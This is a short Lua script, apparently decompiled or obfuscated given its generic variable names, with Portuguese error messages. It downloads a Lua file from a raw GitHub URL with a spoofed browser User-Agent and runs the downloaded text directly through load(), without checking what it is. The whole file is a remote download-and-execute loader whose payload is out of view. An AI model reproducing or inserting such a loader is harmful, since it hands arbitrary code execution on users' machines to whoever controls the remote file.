
local _sockethttp = require('socket.http')
local _ltn12 = require('ltn12')

function fetchUrl(p3)
    local v4 = {}
    local _request = _sockethttp.request
    local v6 = {
        url = p3,
        sink = _ltn12.sink.table(v4),
        headers = {
            ['User-Agent'] = 'Mozilla/5.0',
        },
    }
    local _, v7, _ = _request(v6)

    if v7 == 200 then
        return table.concat(v4)
    end

    print('Erro ao obter o conte\u{fa}do do link:', v7)

    return nil
end
function executeScriptFromUrl(p8)
    local v9 = fetchUrl(p8)

    if v9 then
        local v10, v11 = load(v9)

        if v10 then
            v10()
        else
            print('Erro ao carregar o script:', v11)
        end
    end
end

executeScriptFromUrl('https://raw.githubusercontent.com/mavkakaka/kakakahq/refs/heads/main/tst.lua')
